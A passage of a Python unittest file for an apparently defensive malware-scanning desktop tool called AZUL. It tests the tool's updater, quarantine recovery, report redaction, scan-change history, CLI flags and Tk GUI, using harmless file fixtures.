            self.assertIsNone(info3)
            self.assertEqual(latest3, "9.9.9")

    def test_check_up_to_date_and_error(self):
        from azul import updater
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            info, latest, err = updater.check_for_update(
                "2.0.0", Path(d), _fetch=lambda etag=None: (self._release("v1.0.0"), None))
            self.assertIsNone(info)
            self.assertEqual(latest, "1.0.0")
            self.assertIsNone(err)

            def boom(etag=None):
                raise OSError("network unreachable")
            _i, _l, err2 = updater.check_for_update("1.0.0", Path(d), force=True, _fetch=boom)
            self.assertIn("network unreachable", err2)

    def test_etag_304_reuses_cache(self):
        from azul import updater
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            info, _l, _e = updater.check_for_update(
                "1.0.0", Path(d), force=True,
                _fetch=lambda etag=None: (self._release("v9.9.9"), 'W/"xyz"'))
            self.assertEqual(info.version, "9.9.9")

            def not_modified(etag=None):
                assert etag == 'W/"xyz"', etag
                return None, etag
            info2, latest2, err2 = updater.check_for_update(
                "1.0.0", Path(d), force=True, _fetch=not_modified)
            self.assertIsNone(err2)
            self.assertEqual(info2.version, "9.9.9")
            self.assertEqual(latest2, "9.9.9")

    def test_parse_sums(self):
        from azul.updater import parse_sums
        txt = ("a" * 64 + "  AZUL.exe\n" + "b" * 64 + " *AZUL-Setup.exe\n"
               "garbage line\n" + "c" * 63 + "  short.exe\n")
        out = parse_sums(txt)
        self.assertEqual(out["AZUL.exe"], "a" * 64)
        self.assertEqual(out["AZUL-Setup.exe"], "b" * 64)
        self.assertNotIn("short.exe", out)

    def test_download_asset_progress_and_hash(self):
        from unittest.mock import patch
        from azul import updater

        class FakeResp:
            def __init__(self, data):
                self._data = data
                self._pos = 0
                self.headers = self

            def get_content_length(self):
                return len(self._data)

            def read(self, n=-1):
                if self._pos >= len(self._data):
                    return b""
                chunk = self._data[self._pos:self._pos + (n if n > 0 else 3)]
                self._pos += len(chunk)
                return chunk

            def __enter__(self):
                return self

            def __exit__(self, *a):
                return False

        payload = b"x" * 1000
        seen_progress = []
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            dest = Path(d) / "AZUL.exe"
            with patch.object(updater.urllib.request, "urlopen",
                              return_value=FakeResp(payload)):
                sha = updater.download_asset(
                    "https://example.invalid/AZUL.exe", dest,
                    progress_cb=lambda done, total: seen_progress.append(done))
            self.assertEqual(dest.read_bytes(), payload)
            self.assertEqual(sha, hashlib.sha256(payload).hexdigest())
            self.assertTrue(seen_progress)


class TestNoWindowKwargs(unittest.TestCase):
    def test_helper_platform_behaviour(self):
        from azul.runtime import no_window_kwargs
        kw = no_window_kwargs()
        if sys.platform.startswith("win"):
            self.assertEqual(kw.get("creationflags"), 0x08000000)  # CREATE_NO_WINDOW
        else:
            self.assertEqual(kw, {})


class TestSingleInstanceAndAutostart(unittest.TestCase):
    def test_lock_exclusion_and_activation(self):
        from azul.single_instance import SingleInstance
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            a = SingleInstance(Path(d))
            b = SingleInstance(Path(d))
            self.assertTrue(a.acquire())
            try:
                self.assertFalse(b.acquire())
                b.request_activation()
                self.assertTrue(a.activation_requested())
                self.assertFalse(a.activation_requested())  # consumed
            finally:
                a.release()
            self.assertTrue(b.acquire())
            b.release()

    def test_autostart_command_shape(self):
        from azul.autostart import command_for
        plain = command_for(False)
        minimized = command_for(True)
        self.assertIn("gui", plain)
        self.assertIn("--background", minimized)
        self.assertTrue(all(isinstance(x, str) for x in minimized))

    def test_autostart_registry_roundtrip_windows_only(self):
        if not sys.platform.startswith("win"):
            self.skipTest("Windows-only registry autostart")
        from azul import autostart
        try:
            autostart.set_enabled(True, start_minimized=True)
            self.assertTrue(autostart.is_enabled())
        finally:
            autostart.set_enabled(False)


class TestSelfExclusion(unittest.TestCase):
    def test_never_flags_own_dirs(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            store = IOCStore(base / ".azul" / "t.db")
            scanner = Scanner(store)
            # package dir + data dir are self paths; ordinary temp files are not
            import azul as _pkg
            self.assertTrue(scanner.is_self_path(Path(_pkg.__file__).parent / "scanner.py"))
            self.assertTrue(scanner.is_self_path(base / ".azul" / "azul.db"))
            outside = base / "outside.bin"
            outside.write_bytes(b"hello")
            self.assertFalse(scanner.is_self_path(outside))
            # a matching-hash file inside .azul is skipped, never flagged
            evil = base / ".azul" / "evil.bin"
            evil.write_bytes(b"self-evil")
            h = hashlib.sha256(b"self-evil").hexdigest()
            store.upsert_iocs([IOCRecord(source="t", value=h, ioc_type="sha256",
                                         malware="SelfFam", confidence=99)])
            scan_dir = base / ".azul" / "data"
            scan_dir.mkdir(exist_ok=True)
            (scan_dir / "evil2.bin").write_bytes(b"self-evil")
            res = scanner.scan_paths([scan_dir], scan_processes_flag=False,
                                     scan_network_flag=False, use_cache=False)
            self.assertEqual(res.threats, [])
            self.assertGreaterEqual(res.files_skipped, 1)
            store.close()


class TestReportsDir(unittest.TestCase):
    def test_reports_dir_under_data_dir(self):
        from azul.config import reports_dir
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            self.assertEqual(reports_dir(Path(d)), Path(d) / "reports")

    def test_gui_export_writes_under_data_dir(self):
        try:
            root, app, tmp = TestGuiBackground._make_app(self)
        except Exception as e:
            self.skipTest(f"no Tk display available: {e}")
        try:
            with patch("azul.ui.messagebox.askyesno", return_value=True), \
                    patch("azul.ui.messagebox.showinfo"):
                app._on_export()
            written = list((app.data_dir / "reports").glob("*.html"))
            self.assertTrue(written, "export should land in <data-dir>/reports")
            self.assertTrue(list((app.data_dir / "reports").glob("*.json")))
        finally:
            app._final_close()
            tmp.cleanup()


class TestExportSnapshot(unittest.TestCase):
    def test_export_preserves_scan_snapshot(self):
        try:
            root, app, tmp = TestGuiBackground._make_app(self)
        except Exception as e:
            self.skipTest(f"no Tk display available: {e}")
        try:
            from unittest.mock import patch as _patch
            scan_dir = Path(tmp.name) / "scan"
            scan_dir.mkdir(exist_ok=True)
            for i in range(3):
                (scan_dir / f"n{i}.txt").write_text("plain text")
            res = app.scanner.scan_paths([scan_dir], scan_processes_flag=False,
                                         scan_network_flag=False, use_cache=False)
            self.assertEqual(res.files_scanned, 3)
            # simulate scan_done snapshot capture, then change the form paths
            res.feed_stats = app.store.stats()
            app._last_scan_result = res
            app._last_scan_feed = res.feed_stats
            app._threats = []
            app.paths_list.delete(0, "end")
            app.paths_list.insert("end", r"C:\changed\elsewhere")
            with _patch("azul.ui.messagebox.askyesno", return_value=True), \
                    _patch("azul.ui.messagebox.showinfo"):
                app._on_export()
            data = json.loads(next((app.data_dir / "reports").glob("*.json")).read_text(encoding="utf-8"))
            self.assertEqual(data["scan"]["files_scanned"], 3)
            self.assertEqual(data["scan"]["started_at"], res.started_at)
            self.assertEqual(data["scan"]["roots"], res.roots)
            self.assertEqual(data["scan"]["threat_count"], 0)
        finally:
            app._final_close()
            tmp.cleanup()


class TestScanStatus(unittest.TestCase):
    def test_cancelled_status_and_report(self):
        from azul.report import build_report, render_html, render_text
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            scan_dir = base / "s"; scan_dir.mkdir()
            for i in range(3):
                (scan_dir / f"n{i}.txt").write_text("plain text")
            store = IOCStore(base / "c.db")
            scanner = Scanner(store)

            def cancel_after_first(path, result):
                scanner.cancel.set()

            res = scanner.scan_paths([scan_dir], scan_processes_flag=False,
                                     scan_network_flag=False, use_cache=False, workers=1,
                                     progress_cb=cancel_after_first)
            self.assertEqual(res.status, "cancelled")
            self.assertEqual(res.files_scanned + res.files_cached, 1)
            # streaming discovery stops at cancellation: only 1 candidate was yielded
            self.assertEqual(res.files_discovered, 1)
            txt = render_text(build_report(res, store.stats()))
            self.assertIn("CANCELLED", txt)
            self.assertIn("1 files checked", txt)
            self.assertNotIn("No threats matched the current abuse.ch feed", txt)
            html = render_html(build_report(res, store.stats()))
            self.assertIn("SCAN CANCELLED", html)
            store.close()

    def test_partial_and_failed_status(self):
        from unittest.mock import Mock
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            scan_dir = base / "s"; scan_dir.mkdir()
            (scan_dir / "a.txt").write_text("x")
            store = IOCStore(base / "p.db")
            scanner = Scanner(store)
            scanner.scan_persistence = Mock(side_effect=RuntimeError("boom"))
            res = scanner.scan_paths([scan_dir], scan_processes_flag=False,
                                     scan_network_flag=False, persistence_flag=True,
                                     use_cache=False)
            self.assertEqual(res.status, "partial")
            scanner2 = Scanner(store)
            scanner2._scan_paths_inner = Mock(side_effect=RuntimeError("kaput"))
            res2 = scanner2.scan_paths([scan_dir])
            self.assertEqual(res2.status, "failed")
            self.assertTrue(any("kaput" in e for e in res2.errors))
            store.close()


class TestQuarantineRecovery(unittest.TestCase):
    def test_failed_sidecar_write_recovers_on_list(self):
        from azul.scanner import _write_json_atomic, quarantine_file, list_quarantine_entries, restore_quarantined
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            src = base / "note.txt"
            src.write_text("important text")
            qdir = base / "q"
            real_write = _write_json_atomic
            calls = {"n": 0}

            def flaky(path, data):
                calls["n"] += 1
                if calls["n"] == 2:
                    raise OSError("simulated metadata failure")
                return real_write(path, data)

            with patch("azul.scanner._write_json_atomic", side_effect=flaky):
                with self.assertRaises(OSError):
                    quarantine_file(src, qdir)
            self.assertFalse(src.exists())  # moved, but not yet indexed
            entries = list_quarantine_entries(qdir)  # reconciles + finalizes
            self.assertEqual(len(entries), 1)
            self.assertTrue(entries[0]["exists"])
            out = restore_quarantined(entries[0]["quarantined_path"])
            self.assertEqual(Path(out).read_text(), "important text")

    def test_failed_move_leaves_original_and_no_pending(self):
        from azul.scanner import quarantine_file, list_quarantine_entries
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            src = base / "note.txt"
            src.write_text("stay here")
            qdir = base / "q"
            with patch("azul.scanner._shutil.move", side_effect=OSError("move failed")):
                with self.assertRaises(OSError):
                    quarantine_file(src, qdir)
            self.assertTrue(src.exists())
            self.assertEqual(list_quarantine_entries(qdir), [])
            self.assertEqual(list(qdir.glob(".pending-*.json")), [])

    def test_unindexed_file_listed_for_recovery(self):
        from azul.scanner import list_quarantine_entries, restore_quarantined
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            qdir = Path(d) / "q"
            qdir.mkdir()
            stray = qdir / "20261213-120000__stray.bin"
            stray.write_bytes(b"stray")
            entries = list_quarantine_entries(qdir)
            self.assertEqual(len(entries), 1)
            self.assertTrue(entries[0].get("unindexed"))
            with self.assertRaises(RuntimeError):
                restore_quarantined(stray)

    def test_crashed_after_move_reconciles(self):
        import shutil as _shutil
        from azul.scanner import _write_json_atomic, hash_file, list_quarantine_entries
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            src = base / "note.txt"
            src.write_text("moved but not indexed")
            qdir = base / "q"; qdir.mkdir()
            dest = qdir / "20261213-120000__abcd1234__note.txt"
            _shutil.copy(str(src), str(dest))
            src.unlink()  # simulate crash between move and sidecar write
            h = hash_file(dest)
            _write_json_atomic(qdir / ".pending-deadbeef.json", {
                "original_path": str(src), "quarantined_path": str(dest),
                "sha256": h["sha256"], "md5": h["md5"], "sha1": h["sha1"],
                "quarantined_at": "2026-12-13T12:00:00Z", "item_id": "deadbeef",
                "state": "pending"})
            entries = list_quarantine_entries(qdir)
            self.assertEqual(len(entries), 1)
            self.assertEqual(entries[0]["original_path"], str(src))
            self.assertEqual(list(qdir.glob(".pending-*.json")), [])


class TestConfigDpapi(unittest.TestCase):
    def test_windows_dpapi_roundtrip_migration_forget(self):
        if not sys.platform.startswith("win"):
            self.skipTest("DPAPI is Windows-only")
        from azul.config import forget_api_key, resolve_api_key, save_api_key
        clean_env = {k: v for k, v in os.environ.items()
                     if k not in ("ABUSECH_API_KEY", "AZUL_API_KEY")}
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            with patch.dict(os.environ, clean_env, clear=True):
                (base / "config.json").write_text(
                    json.dumps({"api_key": "dummy-legacy-key-123456"}), encoding="utf-8")
                self.assertEqual(resolve_api_key(data_dir=base), "dummy-legacy-key-123456")
                save_api_key("dummy-legacy-key-123456", base)
                raw = (base / "config.json").read_text(encoding="utf-8")
                self.assertNotIn("dummy-legacy-key", raw)
                self.assertIn("api_key_dpapi", raw)
                self.assertEqual(resolve_api_key(data_dir=base), "dummy-legacy-key-123456")
                self.assertTrue(forget_api_key(base))
                self.assertEqual(resolve_api_key(data_dir=base), "")


class TestWhyFlagged(unittest.TestCase):
    def test_confirmed_vs_heuristic_wording(self):
        from azul.models import Threat
        from azul.report import build_report, render_text
        from azul.severity import why_flagged
        confirmed = Threat(kind="file_hash", severity="high", score=90, title="Known bad",
                           indicator="x.exe", malware="Fam", confidence=85, source="malwarebazaar")
        w = why_flagged(confirmed)
        self.assertTrue(w.startswith("Confirmed"), w)
        self.assertIn("exactly matches", w)
        fuzzy = Threat(kind="fuzzy_match", severity="low", score=30, title="Fuzzy",
                       indicator="y.exe", malware="Fam2", confidence=40, source="heuristic",
                       notes=["Weak fuzzy evidence: shared import profile."])
        self.assertIn("Heuristic lead", why_flagged(fuzzy))
        self.assertIn("Weak fuzzy", why_flagged(fuzzy))
        net = {"kind": "network_connection", "source": "threatfox", "malware": "Bot",
               "confidence": 75, "title": "C2", "notes": []}
        self.assertIn("live connection", why_flagged(net))
        txt = render_text(build_report(
            __import__("azul.models", fromlist=["ScanResult"]).ScanResult(
                roots=["/tmp"], threats=[confirmed]), {"total_iocs": 5}))
        self.assertIn("why flagged:", txt)


class TestScanChanges(unittest.TestCase):
    def _scan(self, store, roots, threats, status="complete"):
        from azul.models import ScanResult
        res = ScanResult(started_at="2026-01-01T00:00:00Z", finished_at="2026-01-01T00:01:00Z",
                         files_scanned=3, roots=list(roots), threats=list(threats), status=status)
        return store.record_scan(res, source="test")

    def test_new_recurring_resolved_unchecked(self):
        from azul.models import Threat
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            root = str(base / "scope")
            store = IOCStore(base / "ch.db")

            def T(name, kind="file_hash", malware="Fam"):
                p = str(base / "scope" / name)
                return Threat(kind=kind, severity="high", score=90, title="t",
                              indicator=p, malware=malware, path=p)

            a, b = T("a.exe"), T("b.exe")
            self._scan(store, [root], [a, b])
            id2 = self._scan(store, [root], [b])
            ch = store.scan_changes()
            self.assertEqual(ch["current_scan_id"], id2)
            self.assertTrue(ch["equivalent"])
            self.assertEqual([i["path"] for i in ch["recurring"]], [b.path])
            self.assertEqual([i["path"] for i in ch["resolved"]], [a.path])
            self.assertEqual(ch["new"], [])
            self.assertEqual(ch["unchecked"], [])
            # partial current scan: nothing may be marked resolved
            self._scan(store, [root], [], status="partial")
            ch = store.scan_changes()
            self.assertEqual(ch["resolved"], [])
            self.assertEqual([i["path"] for i in ch["unchecked"]], [b.path])
            # out-of-scope item (path outside roots) gone in a complete scan -> unchecked
            outside = Threat(kind="persistence_hash", severity="high", score=90, title="t",
                             indicator=str(base / "elsewhere" / "c.exe"), malware="Fam",
                             path=str(base / "elsewhere" / "c.exe"))
            self._scan(store, [root], [outside])
            self._scan(store, [root], [])
            ch = store.scan_changes()
            self.assertEqual(ch["resolved"], [])
            self.assertEqual(len(ch["unchecked"]), 1)
            store.close()


class TestRedactedReport(unittest.TestCase):
    def test_paths_hashes_pid_redacted_original_kept(self):
        from azul.models import ScanResult, Threat
        from azul.report import build_report, redact_report, render_text
        home = r"C:\Users\alice"
        path = home + r"\Downloads\evil.exe"
        res = ScanResult(started_at="2026-01-01T00:00:00Z", roots=[home + r"\Downloads"],
                         threats=[Threat(kind="file_hash", severity="high", score=90, title="t",
                                         indicator=path, malware="Fam", path=path, pid=4242,
                                         process_name="evil.exe",
                                         hashes={"sha256": "a" * 64, "md5": "b" * 32},
                                         source="test")])
        report = build_report(res, {"total_iocs": 12})
        red, preview = redact_report(report, home=home)
        blob = json.dumps(red)
        self.assertNotIn("alice", blob)
        self.assertNotIn("a" * 64, blob)
        self.assertTrue(red["redacted"])
        self.assertIsNone(red["scan"]["threats"][0]["pid"])
        self.assertIn("aaaaaaaa", blob)
        self.assertTrue(any("threat 1" in line for line in preview))
        self.assertIn(home, report["scan"]["threats"][0]["path"])  # original untouched
        self.assertIn("evil.exe", render_text(red))


class TestDeepSelectionPreview(unittest.TestCase):
    def test_selection_recorded_and_logged(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            scan = base / "s"; scan.mkdir()
            (scan / "prog.exe").write_bytes(b"not a real PE, candidate by suffix")
            logs: list = []
            store = IOCStore(base / "deep.db")
            scanner = Scanner(store, log_cb=logs.append)
            scanner.online_client = _FakeDeepClient()
            res = scanner.scan_paths([scan], scan_processes_flag=False, scan_network_flag=False,
                                     deep_flag=True, use_cache=False, workers=1)
            self.assertEqual(len(res.deep_check_selection), 1)
            self.assertIn("prog.exe", res.deep_check_selection[0]["path"])
            self.assertTrue(any("[deep] selection preview" in m for m in logs), logs)
            self.assertTrue(any("sending SHA-256" in m for m in logs), logs)
            store.close()


class TestCliLocalOnlyAndSupport(unittest.TestCase):
    def test_parser_flags(self):
        from azul.cli import build_parser
        args = build_parser().parse_args(["scan", "--local-only", "--deep-online"])
        self.assertTrue(args.local_only)
        self.assertTrue(args.deep_online)
        hargs = build_parser().parse_args(["history", "--changes"])
        self.assertTrue(hargs.changes)

    def test_local_only_scan_writes_redacted_support(self):
        from azul.cli import main
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            base = Path(d)
            scan = base / "s"; scan.mkdir()
            (scan / "note.txt").write_text("plain text fixture")
            rc = main(["scan", str(scan), "--local-only", "--deep-online", "--redacted-support",
                       "--no-processes", "--no-network", "--no-persistence",
                       "--data-dir", str(base / "data"), "--output-dir", str(base / "out")])
            self.assertEqual(rc, 0)
            support = sorted((base / "out").glob("azul-support-*.json"))
            self.assertTrue(support, list((base / "out").iterdir()))
            data = json.loads(support[0].read_text(encoding="utf-8"))
            self.assertTrue(data["redacted"])
            self.assertTrue(data["scan"]["scan_settings"]["local_only"])
            self.assertFalse(data["scan"]["scan_settings"]["deep_online"])


class TestGuiViews(unittest.TestCase):
    def test_separate_views_and_presets(self):
        try:
            root, app, tmp = TestGuiBackground._make_app(self)
        except Exception as e:
            self.skipTest(f"no Tk display available: {e}")
        try:
            tabs = [app.notebook.tab(i, "text") for i in range(app.notebook.index("end"))]
            self.assertEqual(tabs, ["Scan", "Monitor", "Quarantine", "History", "Settings"])
            self.assertTrue(hasattr(app, "monitor_tree"))
            self.assertTrue(hasattr(app, "quar_tree"))
            self.assertTrue(hasattr(app, "changes_tree"))
            self.assertTrue(hasattr(app, "monitor_btn_tab"))
            app._on_quarantine_manager()
            sel = app.notebook.nametowidget(app.notebook.select())
            self.assertIs(sel, app.tab_quarantine)
            app.opt_feed.set(True)
            app.opt_deep.set(True)
            app._on_local_only_preset()
            self.assertFalse(app.opt_feed.get())
            self.assertFalse(app.opt_deep.get())
            # why flagged appears in the detail pane
            from azul.models import Threat as _Threat
            app._add_threat_row(_Threat(kind="file_hash", severity="high", score=90, title="x",
                                        indicator="y.exe", malware="Fam", confidence=80,
                                        source="malwarebazaar"))
            app.tree.selection_set("0")
            app._on_select()
            self.assertIn("Why flagged:", app.detail.get("1.0", "end"))
            # support files write + stay under data dir
            from azul.models import ScanResult as _SR
            from azul.report import build_report as _br, redact_report as _rr
            res = _SR(roots=[tmp.name])
            red, _prev = _rr(_br(res, app.store.stats()))
            paths = app._write_support_files(red)
            self.assertTrue(all(p.exists() for p in paths))
            self.assertIn("REDACTED SUPPORT REPORT", paths[0].read_text(encoding="utf-8"))
        finally:
            app._final_close()
            tmp.cleanup()


class TestGuiTheme(unittest.TestCase):
    def test_dark_by_default_and_toggle(self):
        try:
            import tkinter as tk
            from azul.ui import DARK_PALETTE, LIGHT_PALETTE, AzulApp
            root = tk.Tk()
        except Exception as e:  # headless CI without a display
            self.skipTest(f"no Tk display available: {e}")
        root.withdraw()
        try:
            tmpctx = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        except TypeError:  # Python < 3.10
            tmpctx = tempfile.TemporaryDirectory()
        with tmpctx as d:
            app = AzulApp(root, data_dir=Path(d))
            try:
                # dark is the default
                self.assertTrue(app.dark_var.get())
                self.assertEqual(app.detail.cget("bg").lower(), DARK_PALETTE["field"])
                self.assertEqual(root.cget("bg").lower(), DARK_PALETTE["bg"])
                # toggle to light
                app.dark_var.set(False)
                app._apply_theme()
                self.assertEqual(app.detail.cget("bg").lower(), LIGHT_PALETTE["field"])
                # and back to dark
                app.dark_var.set(True)
                app._apply_theme()
                self.assertEqual(app.detail.cget("bg").lower(), DARK_PALETTE["field"])
                # response/history widgets exist and history refresh is safe on an empty DB
                self.assertTrue(hasattr(app, "notebook"))
                self.assertTrue(hasattr(app, "scan_tree"))
                self.assertTrue(hasattr(app, "det_tree"))
                self.assertTrue(hasattr(app, "kill_btn"))
                self.assertTrue(hasattr(app, "qmgr_btn"))
                self.assertTrue(hasattr(app, "opt_persist"))
                self.assertTrue(hasattr(app, "opt_rt"))
                self.assertTrue(hasattr(app, "opt_deep"))
                self.assertTrue(hasattr(app, "opt_update"))
                self.assertTrue(hasattr(app, "opt_startmin"))
                self.assertTrue(hasattr(app, "opt_autostart"))
                # column defaults (user-tuned proportions) + persistence roundtrip
                self.assertEqual(int(app.tree.column("malware", "width")), 250)
                self.assertEqual(int(app.det_tree.column("malware", "width")), 215)
                app.tree.column("malware", width=333)
                app._save_column_widths()
                _saved = json.loads((app.data_dir / "ui_columns.json").read_text(encoding="utf-8"))
                self.assertEqual(_saved["threats"]["malware"], 333)
                app._refresh_history()
                # clear actions: threats list + activity log
                from azul.models import Threat as _Threat
                app._add_threat_row(_Threat(kind="file_hash", severity="high", score=90,
                                            title="x", indicator="y"))
                self.assertEqual(len(app._threats), 1)
                app._log("hello-clear-test")
                app._clear_threats()
                self.assertEqual(app._threats, [])
                self.assertEqual(app.tree.get_children(), ())
                self.assertEqual(app.card_vars["threats"].get(), "—")
                app._clear_activity_log()
                self.assertIn("cleared", app.log.get("1.0", "end"))
                # footer Discord button opens the community link
                self.assertTrue(hasattr(app, "discord_btn"))
                with patch("azul.ui.webbrowser.open") as _open:
                    app.discord_btn.invoke()
                    _open.assert_called_once_with("https://ox0n.cloud/")
            finally:
                app._final_close()


if __name__ == "__main__":
    unittest.main()
